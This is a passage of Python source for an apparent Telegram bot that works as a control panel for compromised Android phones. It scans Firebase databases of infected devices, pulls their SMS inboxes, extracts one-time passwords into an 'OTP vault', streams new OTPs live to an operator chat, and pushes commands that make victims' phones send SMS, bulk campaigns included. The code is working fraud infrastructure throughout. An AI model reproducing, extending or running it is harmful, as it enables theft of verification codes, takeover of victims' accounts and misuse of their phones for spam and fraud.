                    ]

                cur.execute("""
                    SELECT phone, sender, otp, body, ts_ist
                    FROM fresh_otp_vault
                    ORDER BY id DESC
                    LIMIT 40;
                """)
                orows = cur.fetchall()
                with DATA_LOCK:
                    OTP_VAULT = [
                        {"phone": r[0], "sender": r[1] or "", "otp": r[2] or "", "body": r[3] or "", "ts_ist": r[4] or ""}
                        for r in orows
                    ]

                cur.execute("""
                    SELECT from_phone, to_phone, sim_slot, message, panel, status, ts_ist
                    FROM fresh_sent_sms
                    ORDER BY id DESC
                    LIMIT 40;
                """)
                srows = cur.fetchall()
                with DATA_LOCK:
                    SENT_SMS_LOG = [
                        {
                            "from_phone": r[0], "to_phone": r[1], "sim_slot": int(r[2] or 0),
                            "message": r[3] or "", "panel": r[4] or "", "status": r[5] or "", "ts_ist": r[6] or ""
                        }
                        for r in srows
                    ]
                cur.execute("SELECT phone FROM fresh_bulk_optouts;")
                with DATA_LOCK:
                    BULK_OPT_OUTS = {r[0] for r in cur.fetchall() if r[0]}

                cur.execute("""
                    SELECT sender_mode, total_targets, sent_count, failed_count, skipped_optout, duration_sec, preview, ts_ist
                    FROM fresh_bulk_campaigns
                    ORDER BY id DESC
                    LIMIT 25;
                """)
                brows = cur.fetchall()
                with DATA_LOCK:
                    BULK_CAMPAIGNS = [
                        {
                            "sender_mode": r[0] or "single",
                            "total_targets": int(r[1] or 0),
                            "sent_count": int(r[2] or 0),
                            "failed_count": int(r[3] or 0),
                            "skipped_optout": int(r[4] or 0),
                            "duration_sec": float(r[5] or 0.0),
                            "preview": r[6] or "",
                            "ts_ist": r[7] or "",
                        }
                        for r in brows
                    ]
            logger.info(
                f"✅ Loaded Fresh V6 DB: {len(STORE['panels'])} panels, "
                f"{len(STORE['custom_filters'])} filters, {len(CLAIMED_POOL)} claimed, "
                f"{len(OTP_VAULT)} OTPs, {len(SENT_SMS_LOG)} sent SMS, {len(USED_NUMBERS)} used."
            )
        except Exception as e:
            logger.error(f"Error loading DB: {e}")
        finally:
            if not conn.closed:
                conn.close()

    if not loaded_from_db and os.path.exists(STORE_FILE):
        try:
            with open(STORE_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
            with DATA_LOCK:
                for k, v in data.items():
                    if k in STORE:
                        STORE[k] = v
                for c in data.get("claimed_pool", []):
                    if isinstance(c, dict) and c.get("phone"):
                        CLAIMED_POOL.append(c)
            if STORE.get("last_chat_id") and not CURRENT_CHAT_ID:
                CURRENT_CHAT_ID = STORE.get("last_chat_id")
        except Exception:
            pass

    _import_legacy_local_files()


def save_store():
    with STORE_SAVE_LOCK:
        with DATA_LOCK:
            data = dict(STORE)
            data["panels"] = list(STORE.get("panels", []))
            data["custom_filters"] = [dict(r) for r in STORE.get("custom_filters", [])]
            claimed_snap = list(CLAIMED_POOL[:30])

        conn = get_db_connection()
        if conn:
            try:
                with conn.cursor() as cur:
                    cur.execute("""
                        INSERT INTO fresh_bot_store (id, data, updated_at)
                        VALUES ('fresh_main_store', %s, CURRENT_TIMESTAMP)
                        ON CONFLICT (id) DO UPDATE SET data = EXCLUDED.data, updated_at = CURRENT_TIMESTAMP;
                    """, [json.dumps(data)])
                conn.commit()
            except Exception as e:
                logger.error(f"Error saving store to Postgres: {e}")
            finally:
                conn.close()

        try:
            local_dump = dict(data)
            local_dump["claimed_pool"] = claimed_snap
            with open(STORE_FILE, "w", encoding="utf-8") as f:
                json.dump(local_dump, f, indent=2)
        except Exception:
            pass


def persist_used_number(phone: str):
    if not phone:
        return
    with DATA_LOCK:
        already = phone in USED_NUMBERS
        USED_NUMBERS.add(phone)
    if already:
        return
    try:
        with open(USED_NUMBERS_FILE, "a", encoding="utf-8") as f:
            f.write(f"{phone}\n")
    except Exception:
        pass
    conn = get_db_connection()
    if conn:
        try:
            with conn.cursor() as cur:
                cur.execute("INSERT INTO fresh_used_numbers (phone) VALUES (%s) ON CONFLICT (phone) DO NOTHING;", [phone])
            conn.commit()
        except Exception:
            pass
        finally:
            conn.close()


def persist_claimed_entry(entry: Dict[str, Any]):
    phone = entry.get("phone", "")
    if not phone:
        return
    with DATA_LOCK:
        global CLAIMED_POOL
        CLAIMED_POOL = [c for c in CLAIMED_POOL if c.get("phone") != phone]
        CLAIMED_POOL.insert(0, entry)
        if len(CLAIMED_POOL) > 30:
            CLAIMED_POOL = CLAIMED_POOL[:30]

    v = entry.get("vitality", {})
    conn = get_db_connection()
    if conn:
        try:
            with conn.cursor() as cur:
                cur.execute("""
                    INSERT INTO fresh_claimed_pool (phone, cid, panel, badge, battery, model, claimed_at, updated_at)
                    VALUES (%s, %s, %s, %s, %s, %s, %s, CURRENT_TIMESTAMP)
                    ON CONFLICT (phone) DO UPDATE SET
                        cid = EXCLUDED.cid, panel = EXCLUDED.panel, badge = EXCLUDED.badge,
                        battery = EXCLUDED.battery, model = EXCLUDED.model,
                        claimed_at = EXCLUDED.claimed_at, updated_at = CURRENT_TIMESTAMP;
                """, [
                    phone, str(entry.get("cid", "")), str(entry.get("panel", "")),
                    str(v.get("badge", "🟢 Online")), str(v.get("battery", "N/A")),
                    str(v.get("model", "Android")), float(entry.get("claimed_at", time.time())),
                ])
            conn.commit()
        except Exception:
            pass
        finally:
            conn.close()
    save_store()


def persist_otp_vault_hit(phone: str, sender: str, otp: str, body: str, ts_ist: str):
    item = {"phone": phone, "sender": sender, "otp": otp or "", "body": body[:200], "ts_ist": ts_ist}
    with DATA_LOCK:
        OTP_VAULT.insert(0, item)
        if len(OTP_VAULT) > 40:
            OTP_VAULT[:] = OTP_VAULT[:40]
    conn = get_db_connection()
    if conn:
        try:
            with conn.cursor() as cur:
                cur.execute(
                    "INSERT INTO fresh_otp_vault (phone, sender, otp, body, ts_ist) VALUES (%s, %s, %s, %s, %s);",
                    [phone, sender, otp or "", body[:300], ts_ist]
                )
            conn.commit()
        except Exception:
            pass
        finally:
            conn.close()


def persist_sent_sms_log(from_phone: str, to_phone: str, sim_slot: int, message: str, panel: str, status: str, ts_ist: str):
    entry = {
        "from_phone": from_phone,
        "to_phone": to_phone,
        "sim_slot": sim_slot,
        "message": message[:250],
        "panel": panel,
        "status": status,
        "ts_ist": ts_ist,
    }
    with DATA_LOCK:
        SENT_SMS_LOG.insert(0, entry)
        if len(SENT_SMS_LOG) > 40:
            SENT_SMS_LOG[:] = SENT_SMS_LOG[:40]
    conn = get_db_connection()
    if conn:
        try:
            with conn.cursor() as cur:
                cur.execute(
                    """
                    INSERT INTO fresh_sent_sms (from_phone, to_phone, sim_slot, message, panel, status, ts_ist)
                    VALUES (%s, %s, %s, %s, %s, %s, %s);
                    """,
                    [from_phone, to_phone, int(sim_slot), message[:400], panel, status, ts_ist]
                )
            conn.commit()
        except Exception:
            pass
        finally:
            conn.close()


def persist_bulk_optout(phone: str, reason: str = "manual"):
    ph = clean_phone(phone)
    if not ph:
        return False
    with DATA_LOCK:
        BULK_OPT_OUTS.add(ph)
    conn = get_db_connection()
    if conn:
        try:
            with conn.cursor() as cur:
                cur.execute(
                    "INSERT INTO fresh_bulk_optouts (phone, reason) VALUES (%s, %s) ON CONFLICT (phone) DO NOTHING;",
                    [ph, reason[:80]],
                )
            conn.commit()
        except Exception:
            pass
        finally:
            conn.close()
    return True


def clear_bulk_optouts():
    with DATA_LOCK:
        BULK_OPT_OUTS.clear()
    conn = get_db_connection()
    if conn:
        try:
            with conn.cursor() as cur:
                cur.execute("TRUNCATE TABLE fresh_bulk_optouts;")
            conn.commit()
        except Exception:
            pass
        finally:
            conn.close()


def persist_bulk_campaign_summary(entry: Dict[str, Any]):
    with DATA_LOCK:
        BULK_CAMPAIGNS.insert(0, entry)
        if len(BULK_CAMPAIGNS) > 25:
            BULK_CAMPAIGNS[:] = BULK_CAMPAIGNS[:25]
    conn = get_db_connection()
    if conn:
        try:
            with conn.cursor() as cur:
                cur.execute(
                    """
                    INSERT INTO fresh_bulk_campaigns (
                        sender_mode, total_targets, sent_count, failed_count,
                        skipped_optout, duration_sec, preview, ts_ist
                    )
                    VALUES (%s, %s, %s, %s, %s, %s, %s, %s);
                    """,
                    [
                        entry.get("sender_mode", "single"),
                        int(entry.get("total_targets", 0)),
                        int(entry.get("sent_count", 0)),
                        int(entry.get("failed_count", 0)),
                        int(entry.get("skipped_optout", 0)),
                        float(entry.get("duration_sec", 0.0)),
                        str(entry.get("preview", ""))[:180],
                        str(entry.get("ts_ist", "")),
                    ],
                )
            conn.commit()
        except Exception:
            pass
        finally:
            conn.close()


def clear_used_numbers_db():
    with DATA_LOCK:
        USED_NUMBERS.clear()
    try:
        with open(USED_NUMBERS_FILE, "w", encoding="utf-8") as f:
            f.write("")
    except Exception:
        pass
    conn = get_db_connection()
    if conn:
        try:
            with conn.cursor() as cur:
                cur.execute("TRUNCATE TABLE fresh_used_numbers;")
            conn.commit()
        except Exception:
            pass
        finally:
            conn.close()


def register_target(target: Dict[str, Any]) -> str:
    global TARGET_SEQ
    with DATA_LOCK:
        TARGET_SEQ += 1
        tid = f"r{TARGET_SEQ}"
        light = {k: v for k, v in target.items() if k != "parsed_msgs"}
        TARGET_REGISTRY[tid] = light
        if len(TARGET_REGISTRY) > 2500:
            for k in list(TARGET_REGISTRY.keys())[:800]:
                TARGET_REGISTRY.pop(k, None)
    return tid


# ─── ASYNC ONLINE-FIRST FIREBASE ENGINE ──────────────────────────────────────
class FreshEngine:
    def __init__(self):
        self.session: Optional[aiohttp.ClientSession] = None

    async def get_session(self) -> aiohttp.ClientSession:
        if self.session is None or self.session.closed:
            connector = aiohttp.TCPConnector(
                limit=180,
                limit_per_host=25,
                ttl_dns_cache=300,
                enable_cleanup_closed=True,
                ssl=False
            )
            self.session = aiohttp.ClientSession(connector=connector, timeout=aiohttp.ClientTimeout(total=8.0))
        return self.session

    async def _fb_get_json(self, url: str, timeout_sec: float = 6.5) -> Tuple[int, Any]:
        s = await self.get_session()
        try:
            async with s.get(url, timeout=timeout_sec) as r:
                if r.status == 200:
                    return 200, await r.json(content_type=None)
                return r.status, None
        except Exception:
            return 0, None

    async def _detect_sms_subpath_and_messages(
        self, base: str, key: str, cid: str, hint: Optional[str] = None
    ) -> Tuple[str, Any]:
        subpaths = [hint] + [sp for sp in ("messages", "sms", "inbox") if sp != hint] if hint else ["messages", "sms", "inbox"]
        for sp in subpaths[:3]:
            st, data = await self._fb_get_json(_fb_url(base, f"{sp}/{cid}.json", key), 7.0)
            if st == 200 and isinstance(data, (dict, list)) and data:
                PANEL_SUBPATH_CACHE[base] = sp
                return sp, data
            if st == 0:
                break
        return hint or "messages", None

    async def _fetch_client_record(self, base: str, key: str, cid: str, root_hint: Optional[str] = None) -> Optional[dict]:
        roots = [root_hint] + [rk for rk in ROOT_KEYS[:3] if rk != root_hint] if root_hint else ROOT_KEYS[:3]
        for rk in roots:
            st, cdata = await self._fb_get_json(_fb_url(base, f"{rk}/{cid}.json", key), 2.5)
            if st == 200 and isinstance(cdata, dict) and cdata:
                return cdata
        return None

    def _build_vitality(self, parsed_msgs: List[Tuple[float, str, str, str, dict]], cdata: Optional[dict]) -> Dict[str, Any]:
        last_ts = parsed_msgs[0][0] if parsed_msgs else 0.0
        msg_count = len(parsed_msgs)
        battery = "N/A"
        model = "Android"
        carrier = extract_carrier_from_client(cdata) if cdata else "N/A"
        client_online = False

        if isinstance(cdata, dict):
            b_lvl = cdata.get("battery") or cdata.get("batteryLevel") or cdata.get("batteryPercentage")
            if b_lvl is not None:
                battery = str(b_lvl) if "%" in str(b_lvl) else f"{b_lvl}%"
            m_name = cdata.get("model") or cdata.get("deviceModel") or cdata.get("manufacturer") or cdata.get("deviceName")
            if m_name:
                model = str(m_name).strip()[:32]
            client_online = _is_online(cdata)

        if last_ts > 0:
            rel_str, _ = format_msg_time(last_ts)
            diff_sec = max(0.0, (time.time() * 1000.0 - last_ts) / 1000.0)
            if client_online:
                badge = f"🟢 Online ({rel_str})"
            elif diff_sec <= 600:
                badge = f"🟡 Recent ({rel_str})"
            else:
                badge = f"🔴 Offline ({rel_str})"
        else:
            badge = "🟢 Online (Clean)" if client_online else "🔴 Offline"

        return {
            "online": client_online,
            "badge": badge,
            "last_ts": last_ts,
            "battery": battery,
            "model": model,
            "carrier": carrier,
            "msg_count": msg_count,
        }

    async def check_device_vitality(self, panel_entry: str, cid: str, sp_hint: Optional[str] = None) -> Dict[str, Any]:
        base, key = _parse_panel_entry(panel_entry)
        (_, msgs_raw), cdata = await asyncio.gather(
            self._detect_sms_subpath_and_messages(base, key, cid, hint=sp_hint or PANEL_SUBPATH_CACHE.get(base)),
            self._fetch_client_record(base, key, cid)
        )
        parsed = parse_messages_list(msgs_raw, include_future=False) if msgs_raw else []
        return self._build_vitality(parsed, cdata)

    async def fetch_latest_5_messages(self, panel_entry: str, cid: str, phone: str, sp_hint: Optional[str] = None) -> str:
        base, key = _parse_panel_entry(panel_entry)
        sp, msgs_raw = await self._detect_sms_subpath_and_messages(base, key, cid, hint=sp_hint or PANEL_SUBPATH_CACHE.get(base))
        if not msgs_raw:
            return f"📭 Inbox is empty on device <code>{html.escape(cid)}</code>."

        parsed = parse_messages_list(msgs_raw, include_future=False)
        if not parsed:
            return f"📭 Koi valid current/past SMS nahi mila on <code>{html.escape(cid)}</code>."

        top5 = parsed[:5]
        latest_ts = top5[0][0]
        rel_time, exact_time = format_msg_time(latest_ts)

        out = [
            f"📩 <b>LATEST SMS FOR</b> <code>{html.escape(phone)}</code>",
            "━━━━━━━━━━━━━━━━━━━━━━",
            f"🕒 <b>LATEST VALID SMS:</b> <code>{exact_time} ({rel_time})</code>",
            f"📂 <b>Subpath:</b> <code>/{html.escape(sp)}</code>",
            "━━━━━━━━━━━━━━━━━━━━━━\n",
        ]
        for i, (ts_val, _, sender, body, _) in enumerate(top5, 1):
            dtime = datetime.fromtimestamp(ts_val / 1000.0, tz=IST).strftime("%d-%b %I:%M:%S %p") if ts_val > 0 else "N/A"
            otp = extract_otp(body)
            otp_line = f"\n🔑 <b>OTP:</b> <code>{html.escape(otp)}</code>" if otp else ""
            out.append(
                f"<b>{i}. [{html.escape(sender)}]</b> <i>({html.escape(dtime)} IST)</i>\n"
                f"💬 {html.escape(body)}{otp_line}\n"
            )
        out.append("━━━━━━━━━━━━━━━━━━━━━━")
        return "\n".join(out)

    async def scan_and_rank_all_devices(self, notify_chat: Optional[int] = None) -> List[Dict[str, Any]]:
        global IS_SCANNING, LAST_SCAN_TIME, LAST_SCAN_DURATION, ALL_ONLINE_CACHE
        if IS_SCANNING:
            return RANKED_DEVICES

        IS_SCANNING = True
        t0 = time.time()
        add_to_queue("🔍 Fast Online Scan sweep start...")
        try:
            with DATA_LOCK:
                panels = list(STORE.get("panels", []))
            eff_conc = min(180, max(60, int(STORE.get("concurrency", 120))))
            sem = asyncio.Semaphore(eff_conc)

            # Preload cid -> phone fallback map from devs.json (strictly used only for confirmed ONLINE devices)
            cid_phone_hints: Dict[str, str] = {}
            if os.path.exists(DEVS_FILE):
                try:
                    with open(DEVS_FILE, "r", encoding="utf-8", errors="ignore") as f:
                        dcache = json.load(f)
                    if isinstance(dcache, list):
                        for d in dcache:
                            if isinstance(d, dict) and d.get("cid") and d.get("phone"):
                                ph = clean_phone(d.get("phone"))
                                if ph:
                                    cid_phone_hints[str(d["cid"])] = ph
                except Exception:
                    pass

            SCAN_PROGRESS.update({"phase": "Stage 1/2: Panels Discovery", "done": 0, "total": len(panels)})

            alive_panels = 0
            locked_panels = 0
            error_panels = 0
            online_candidates: List[Dict[str, Any]] = []

            async def stage1_panel(panel_entry: str):
                nonlocal alive_panels, locked_panels, error_panels
                base, key = _parse_panel_entry(panel_entry)
                if base in LOCKED_PANELS:
                    locked_panels += 1
                    SCAN_PROGRESS["done"] += 1
                    return
                async with sem:
                    cached_rk = PANEL_ROOT_CACHE.get(base)
                    roots_order = [cached_rk] + [r for r in ("clients", "devices", "users") if r != cached_rk] if cached_rk else ("clients", "devices", "users")
                    found_any = False
                    for rk in roots_order:
                        st, data = await self._fb_get_json(_fb_url(base, f"{rk}.json", key), 7.5)
                        if st == 423 or st == 401:
                            LOCKED_PANELS.add(base)
                            locked_panels += 1
                            SCAN_PROGRESS["done"] += 1
                            return
                        if st == 0:
                            break  # Avoid chaining extra timeouts on unreachable hosts
                        if st == 200 and isinstance(data, dict) and data:
                            PANEL_ROOT_CACHE[base] = rk
                            alive_panels += 1
                            found_any = True
                            for cid, dev in data.items():
                                if isinstance(dev, dict) and _is_online(dev):
                                    online_candidates.append({
                                        "panel": base,
                                        "panel_entry": panel_entry,
                                        "cid": str(cid),
                                        "root_key": rk,
                                        "cdata": dev,
                                    })
                            break
                    if not found_any:
                        error_panels += 1
                    SCAN_PROGRESS["done"] += 1

            await asyncio.gather(*[stage1_panel(p) for p in panels], return_exceptions=True)

            STATS["alive_panels"] = alive_panels
            STATS["locked_panels"] = locked_panels
            STATS["error_panels"] = error_panels
            STATS["total_online_raw"] = len(online_candidates)
            add_to_queue(f"📡 Stage 1: {alive_panels} alive, {len(online_candidates)} online devices")

            SCAN_PROGRESS.update({"phase": "Stage 2/2: Fetching Online SMS", "done": 0, "total": len(online_candidates)})
            enriched_online: List[Dict[str, Any]] = []
            msg_sem = asyncio.Semaphore(eff_conc)

            async def stage2_device(cand: Dict[str, Any]):
                base = cand["panel"]
                _, key = _parse_panel_entry(cand["panel_entry"])
                cid = cand["cid"]
                cdata = cand["cdata"]
                async with msg_sem:
                    try:
                        sp, msgs_raw = await self._detect_sms_subpath_and_messages(base, key, cid, hint=PANEL_SUBPATH_CACHE.get(base))
                        if not msgs_raw and isinstance(cdata, dict):
                            for emb in ("messages", "sms", "inbox"):
                                if isinstance(cdata.get(emb), (dict, list)) and cdata.get(emb):
                                    msgs_raw = cdata.get(emb)
                                    sp = f"{cand['root_key']}/{cid}/{emb}"
                                    break

                        parsed_msgs = parse_messages_list(msgs_raw, include_future=False) if msgs_raw else []
                        phone = extract_phone_from_client_dict(cdata)
                        if not phone and msgs_raw:
                            phone = extract_phone_from_messages(msgs_raw)
                        if not phone:
                            phone = cid_phone_hints.get(cid)
                        if not phone or len(phone) != 10 or phone[0] not in "6789":
                            return

                        vitality = self._build_vitality(parsed_msgs, cdata)
                        if not vitality["online"]:
                            return

                        last_ts = parsed_msgs[0][0] if parsed_msgs else 0.0
                        enriched_online.append({
                            "panel": base,
                            "panel_entry": cand["panel_entry"],
                            "cid": cid,
                            "phone": phone,
                            "sms_subpath": sp,
                            "root_key": cand["root_key"],
                            "last_msg_ts": last_ts,
                            "sms_count": len(parsed_msgs),
                            "vitality": vitality,
                            "parsed_msgs": parsed_msgs,
                        })
                    finally:
                        SCAN_PROGRESS["done"] += 1

            await asyncio.gather(*[stage2_device(c) for c in online_candidates], return_exceptions=True)

            by_phone: Dict[str, Dict[str, Any]] = {}
            for item in enriched_online:
                ph = item["phone"]
                prev = by_phone.get(ph)
                if prev is None or item["last_msg_ts"] > prev["last_msg_ts"]:
                    by_phone[ph] = item

            deduped = list(by_phone.values())
            deduped.sort(key=lambda x: x.get("last_msg_ts", 0.0), reverse=True)

            with DATA_LOCK:
                ALL_ONLINE_CACHE = deduped
            rebuild_filtered_pools_from_cache()

            LAST_SCAN_TIME = time.time()
            LAST_SCAN_DURATION = round(LAST_SCAN_TIME - t0, 2)
            STATS["scans_completed"] += 1
            SCAN_PROGRESS.update({"phase": "Done", "done": len(online_candidates), "total": len(online_candidates)})
            add_to_queue(
                f"✅ Sweep {LAST_SCAN_DURATION}s | Online={STATS['total_online_raw']} | "
                f"LiveReady={STATS['total_live_numbers']} | Blocked={STATS['filtered_out']}"
            )
            return RANKED_DEVICES
        finally:
            IS_SCANNING = False

    async def background_prewarmer(self):
        await asyncio.sleep(1.0)
        while True:
            try:
                # Check due scheduled bulk SMS jobs
                now_ts = time.time()
                due_jobs = []
                with DATA_LOCK:
                    remaining = []
                    for job in BULK_SCHEDULED_JOBS:
                        if job.get("run_at", 0) <= now_ts:
                            due_jobs.append(job)
                        else:
                            remaining.append(job)
                    BULK_SCHEDULED_JOBS[:] = remaining
                for job in due_jobs:
                    if not BULK_SMS_STATE.get("running"):
                        threading.Thread(
                            target=run_bulk_sms_worker,
                            args=(
                                job["chat_id"],
                                job["target"],
                                job["targets"],
                                job["msg_tpl"],
                                job["sim_slot"],
                                job["delay_sec"],
                                job.get("sender_mode", "single"),
                                job.get("append_opt_out", True),
                            ),
                            daemon=True,
                        ).start()

                if STORE.get("auto_prewarm", True):
                    with DATA_LOCK:
                        panels_cnt = len(STORE.get("panels", []))
                        cache_empty = len(ALL_ONLINE_CACHE) == 0
                    stale = (LAST_SCAN_TIME == 0.0) or ((time.time() - LAST_SCAN_TIME) > 180.0)
                    if panels_cnt > 0 and (cache_empty or stale) and not IS_SCANNING:
                        await self.scan_and_rank_all_devices()
                await asyncio.sleep(8.0)
            except asyncio.CancelledError:
                break
            except Exception as e:
                logger.debug(f"Prewarmer notice: {e}")
                await asyncio.sleep(8.0)

    async def stream_device_otps(self, target: Dict[str, Any], tid: str, chat_id: int):
        phone = target["phone"]
        cid = target["cid"]
        panel_entry = target.get("panel_entry") or target["panel"]
        base, key = _parse_panel_entry(panel_entry)
        sp_hint = target.get("sms_subpath") or PANEL_SUBPATH_CACHE.get(base) or "messages"

        persist_used_number(phone)
        rebuild_filtered_pools_from_cache()
        seen_mids: Set[str] = set()

        sp, init_data = await self._detect_sms_subpath_and_messages(base, key, cid, hint=sp_hint)
        if isinstance(init_data, dict):
            seen_mids.update(str(k) for k in init_data.keys())
        elif isinstance(init_data, list):
            seen_mids.update(str(i) for i in range(len(init_data)))

        timeout_min = int(STORE.get("stream_timeout_min", 15) or 0)
        start_ts = time.time()
        add_to_queue(f"📡 Stream ON: {phone} (/{sp})")

        try:
            while True:
                if timeout_min > 0 and (time.time() - start_ts) >= (timeout_min * 60):
                    add_to_queue(f"⏱ Auto-expired stream: {phone} ({timeout_min}m)")
                    break

                await asyncio.sleep(1.0)
                st, data = await self._fb_get_json(_fb_url(base, f"{sp}/{cid}.json", key), 3.0)
                if st != 200 or not data:
                    continue

                items = data.items() if isinstance(data, dict) else [(str(idx), v) for idx, v in enumerate(data) if v is not None]
                now_ms = time.time() * 1000.0
                for mid, mdata in items:
                    mid_s = str(mid)
                    if mid_s in seen_mids:
                        continue
                    seen_mids.add(mid_s)
                    if mid_s.lower().startswith("zzzz") or not isinstance(mdata, dict):
                        continue

                    ts_ms = get_msg_timestamp_ms(mdata, mid_s, now_ms=now_ms)
                    if ts_ms <= 0:
                        continue

                    txt = str(mdata.get("message") or mdata.get("body") or mdata.get("text") or mdata.get("content") or "").strip()
                    sender = str(mdata.get("sender") or mdata.get("from") or mdata.get("address") or "UNKNOWN").strip()
                    if not txt:
                        continue

                    otp = extract_otp(txt)
                    now_ist = datetime.now(IST).strftime("%I:%M:%S %p IST")
                    STATS["live_sms"] += 1
                    if otp:
                        STATS["live_otps"] += 1
                    if tid in ACTIVE_STREAMS:
                        ACTIVE_STREAMS[tid]["hits"] += 1

                    persist_otp_vault_hit(phone, sender, otp or "", txt, now_ist)
                    add_to_queue(f"🔥 LIVE SMS {phone} [{sender}]: {otp or txt[:32]}")

                    alert_text = (
                        f"🔥 <b>INCOMING LIVE OTP / SMS!</b>\n"
                        f"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                        f"📱 <b>Phone:</b> <code>{html.escape(phone)}</code>\n"
                        f"🏢 <b>Sender:</b> <code>{html.escape(sender)}</code>\n"
                        f"🕒 <b>Time:</b> <code>{now_ist}</code>\n"
                    )
                    if otp:
                        alert_text += f"\n🔑 <b>LIVE OTP:</b> <code>{html.escape(otp)}</code>\n"
                    alert_text += f"\n💬 <blockquote>{html.escape(txt)}</blockquote>"

                    kb = types.InlineKeyboardMarkup(row_width=2)
                    kb.add(
                        ib("📩 Latest 5 Msg", f"fetch:{tid}", "primary"),
                        ib("⏹ Stop Stream", f"stop_one:{tid}", "danger")
                    )
                    safe_send_message(chat_id, alert_text, parse_mode="HTML", reply_markup=kb)
        except asyncio.CancelledError:
            add_to_queue(f"⏹ Stream stopped: {phone}")
            raise
        finally:
            ACTIVE_STREAMS.pop(tid, None)

    async def lookup_phone_across_cache(self, phone: str) -> Optional[Dict[str, Any]]:
        with DATA_LOCK:
            for pool in (CLAIMED_POOL, ALL_ONLINE_CACHE, RANKED_DEVICES):
                for item in pool:
                    if item.get("phone") == phone:
                        return dict(item)
        return None

    async def _fb_write_json(self, method: str, url: str, payload: dict, timeout_sec: float = 6.0) -> int:
        s = await self.get_session()
        try:
            async with s.request(method, url, json=payload, timeout=timeout_sec) as r:
                return r.status
        except Exception:
            return 0

    @staticmethod
    def build_send_sms_payload(to_raw: str, msg_text: str, sim_slot: int = 0, sender_name: str = "") -> dict:
        to_str = (to_raw or "").strip()
        c10 = clean_phone(to_str)
        if c10:
            raw_num = c10
            plus_num = f"+91{c10}"
            num_91 = f"91{c10}"
        else:
            raw_num = to_str
            plus_num = to_str
            num_91 = to_str

        sim_slot = 1 if int(sim_slot) == 1 else 0
        sim_num = sim_slot + 1
        ts_ms = int(time.time() * 1000)
        cmd_id = f"fotp_{ts_ms}_{sim_num}"
        sname = (sender_name or "").strip()[:32]

        payload = {
            "id": cmd_id,
            "action": "send_sms",
            "command": "sendSMS",
            "commands": "sendSMS",
            "channel": "sms",
            "type": "sms",
            "messageType": "SMS",
            "sendMode": "sms",
            "to": plus_num,
            "address": plus_num,
            "destination": plus_num,
            "number": plus_num,
            "phone": plus_num,
            "phoneNumber": plus_num,
            "mobile": num_91,
            "mobNo": num_91,
            "cleanNumber": raw_num,
            "cleanPhone": raw_num,
            "rawNumber": raw_num,
            "message": msg_text,
            "body": msg_text,
            "msg": msg_text,
            "text": msg_text,
            "sms": msg_text,
            "messageText": msg_text,
            "from": sim_num,
            "fromSlot": sim_num,
            "sim": sim_num,
            "slot": sim_slot,
            "simSlot": sim_slot,
            "simIndex": sim_slot,
            "sim_slot": sim_slot,
            "isSended": False,
            "status": "pending",
            "priority": "high",
            "timestamp": ts_ms,
        }
        if sname:
            payload["sender"] = sname
            payload["senderName"] = sname
            payload["senderId"] = sname
            payload["broadcastId"] = sname
        return payload

    async def send_sms_command(self, target: Dict[str, Any], to_raw: str, msg_text: str, sim_slot: int = 0, sender_name: str = "") -> Dict[str, Any]:
        base, key = _parse_panel_entry(target.get("panel_entry") or target["panel"])
        cid = str(target["cid"])
        rk = target.get("root_key") or PANEL_ROOT_CACHE.get(base) or "clients"
        payload = self.build_send_sms_payload(to_raw, msg_text, sim_slot=sim_slot, sender_name=sender_name)

        # Dispatch across all common panel listener paths concurrently
        client_patch = {
            "action": payload,
            "command": payload,
            "commands": payload,
            "sendSms": payload,
            "send_sms": payload,
            "smsCommand": payload,
        }
        commands_put = dict(payload)
        commands_put["commands"] = {
            "from": payload["from"],
            "isSended": False,
            "message": msg_text,
            "to": payload["cleanNumber"],
        }

        res_codes = await asyncio.gather(
            self._fb_write_json("PATCH", _fb_url(base, f"{rk}/{cid}.json", key), client_patch),
            self._fb_write_json("PUT", _fb_url(base, f"commands/{cid}.json", key), commands_put),
            self._fb_write_json("PUT", _fb_url(base, f"sendSms/{cid}.json", key), payload),
            return_exceptions=True,
        )
        codes = [c if isinstance(c, int) else 0 for c in res_codes]
        ok = any(c in (200, 201, 204) for c in codes)
        return {
            "ok": ok,
            "codes": {"client": codes[0], "commands": codes[1], "sendSms": codes[2]},
            "cmd_id": payload["id"],
            "to": payload["to"],
            "sim": payload["from"],
        }

    async def check_sms_delivery_status(self, target: Dict[str, Any]) -> Dict[str, Any]:
        base, key = _parse_panel_entry(target.get("panel_entry") or target["panel"])
        cid = str(target["cid"])
        rk = target.get("root_key") or PANEL_ROOT_CACHE.get(base) or "clients"
        r1, r2, r3 = await asyncio.gather(
            self._fb_get_json(_fb_url(base, f"commands/{cid}.json", key), 4.0),
            self._fb_get_json(_fb_url(base, f"sendSms/{cid}.json", key), 4.0),
            self._fb_get_json(_fb_url(base, f"{rk}/{cid}/action.json", key), 4.0),
            return_exceptions=True,
        )
        details = []
        is_sent = False
        for name, res in (("commands", r1), ("sendSms", r2), ("action", r3)):
            if isinstance(res, tuple) and res[0] == 200 and isinstance(res[1], dict):
                d = res[1]
                sent_flag = bool(d.get("isSended") is True or str(d.get("status", "")).lower() in ("sent", "delivered", "success", "done"))
                if sent_flag:
                    is_sent = True
                details.append(f"{name}: isSended={d.get('isSended')}, status={d.get('status')}")
        return {"is_sent": is_sent, "details": details}


def _run_async(coro, timeout=45):
    if ENGINE_LOOP is None:
        raise RuntimeError("Async engine loop not running")
    fut = asyncio.run_coroutine_threadsafe(coro, ENGINE_LOOP)
    return fut.result(timeout=timeout)


def _fire_async(coro):
    if ENGINE_LOOP is None:
        return None
    return asyncio.run_coroutine_threadsafe(coro, ENGINE_LOOP)


def start_engine_loop():
    global ENGINE_LOOP, ENGINE_THREAD, ENGINE_INSTANCE
    if ENGINE_THREAD and ENGINE_THREAD.is_alive():
        return
    ready = threading.Event()

    def _runner():
        global ENGINE_LOOP, ENGINE_INSTANCE
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        ENGINE_LOOP = loop
        ENGINE_INSTANCE = FreshEngine()
        loop.create_task(ENGINE_INSTANCE.background_prewarmer())
        ready.set()
        loop.run_forever()

    ENGINE_THREAD = threading.Thread(target=_runner, daemon=True)
    ENGINE_THREAD.start()
    ready.wait(timeout=5)


def start_stream_for_target(target: Dict[str, Any], chat_id: int) -> str:
    tid = register_target(target)
    if not ENGINE_INSTANCE or not ENGINE_LOOP:
        return tid
    if not STORE.get("multi_stream", True) and ACTIVE_STREAMS:
        for sinfo in list(ACTIVE_STREAMS.values()):
            t = sinfo.get("task")
            if t and not t.done():
